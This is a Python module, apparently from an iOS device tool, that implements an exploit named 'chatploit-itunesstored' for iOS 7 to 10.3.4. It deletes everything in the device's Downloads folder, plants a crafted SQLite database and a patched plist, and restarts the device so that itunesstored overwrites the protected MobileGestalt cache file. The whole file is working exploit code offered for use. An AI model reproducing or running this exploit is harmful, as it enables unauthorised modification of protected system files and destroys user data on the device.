import os, sqlite3, tempfile, time
from pymobiledevice3.services.afc import AfcService
from .common import parse_version, restart, wait_for_device
class ChatploitItunesstored:
    name = "chatploit-itunesstored"
    min_ver = (7,); max_ver = (10, 3, 4)
    def __init__(self, log=print): self.log = log
    @classmethod
    def supports(cls, v): return cls.min_ver <= v <= cls.max_ver
    def _build_db(self, sql_bytes, target):
        sql = sql_bytes.decode().replace("TARGET_PATH", target)
        tmp = tempfile.NamedTemporaryFile(delete=False); tmp.close()
        try:
            con = sqlite3.connect(tmp.name); con.executescript(sql); con.commit(); con.close()
            with open(tmp.name, "rb") as f: return f.read()
        finally: os.unlink(tmp.name)
    async def run(self, lockdown, base_dir):
        v = parse_version(lockdown.product_version)
        target = ("/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.mobilegestaltcache/Library/Caches/com.apple.MobileGestalt.plist"
                  if v >= (10, 3) else "/private/var/mobile/Library/Caches/com.apple.MobileGestalt.plist")
        sql_path = os.path.join(base_dir, "payload.sql")
        plist_path = os.path.join(base_dir, "plists", lockdown.product_type, lockdown.product_build_version, "patched.plist")
        if not os.path.isfile(sql_path) or not os.path.isfile(plist_path):
            raise FileNotFoundError("chatploit payload/plist not found")
        db = self._build_db(open(sql_path, "rb").read(), target)
        plist = open(plist_path, "rb").read()
        async with AfcService(lockdown=lockdown) as afc:
            for fn in await afc.listdir("Downloads"): await afc.rm("Downloads/" + fn)
            time.sleep(2)
            await afc.set_file_contents("Downloads/downloads.28.sqlitedb", db)
            await afc.set_file_contents("Downloads/patched.plist", plist)
        await restart(lockdown)
        if not await wait_for_device(): raise TimeoutError("device did not come back")
        return True
